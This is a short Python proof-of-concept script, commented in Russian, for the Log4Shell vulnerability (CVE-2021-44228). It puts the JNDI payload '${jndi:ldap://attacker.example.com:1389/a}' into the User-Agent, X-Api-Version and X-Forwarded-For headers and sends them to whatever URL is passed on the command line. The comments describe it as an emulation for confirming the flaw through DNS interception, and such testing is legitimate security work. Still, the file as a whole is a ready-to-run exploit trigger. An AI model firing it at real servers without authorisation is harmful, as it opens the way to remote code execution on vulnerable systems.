import requests
import sys

def log4shell_poc(target_url):
    """
    PoC для CVE-2021-44228 (Log4Shell)
    Эмулирует эксплуатацию уязвимости путем отправки JNDI-пейлоада в HTTP-заголовках.
    """
    # Вредоносная нагрузка (JNDI lookup). 
    # В реальной атаке вместо 'attacker.example.com' используется DNS-логгер (например, interact.sh)
    payload = "${jndi:ldap://attacker.example.com:1389/a}"
    
    # Инжектируем пейлоад в заголовки, которые чаще всего попадают в логи веб-сервера
    headers = {
        "User-Agent": payload,
        "X-Api-Version": payload,
        "X-Forwarded-For": payload
    }
    
    print(f"[*] Цель: {target_url}")
    print(f"[*] Отправка Log4Shell пейлоада: {payload}")
    
    try:
        # Отправляем GET-запрос. 
        # Сам HTTP-сервер может вернуть обычный код 200 или 404, 
        # так как уязвимость срабатывает на бэкенде в момент логирования запроса.
        response = requests.get(target_url, headers=headers, timeout=5)
        
        print(f"[+] HTTP запрос успешно отправлен. Код ответа сервера: {response.status_code}")
        print("---------------------------------------------------------")
        print("[!] ВНИМАНИЕ: Зафиксирована ПОТЕНЦИАЛЬНАЯ АТАКА (Эмуляция).")
        print("[*] Если сервер использует уязвимую версию Log4j2 и логирует заголовки,")
        print("    он попытается выполнить DNS/LDAP запрос к attacker.example.com.")
        print("[*] Для 100% подтверждения в реальных условиях требуется перехват DNS-трафика.")
        print("---------------------------------------------------------")
        
    except requests.exceptions.RequestException as e:
        print(f"[-] Ошибка подключения к серверу: {e}")

if __name__ == "__main__":
    # URL можно передать как аргумент командной строки, иначе используется example.com
    url = sys.argv[1] if len(sys.argv) > 1 else "http://example.com"
    log4shell_poc(url)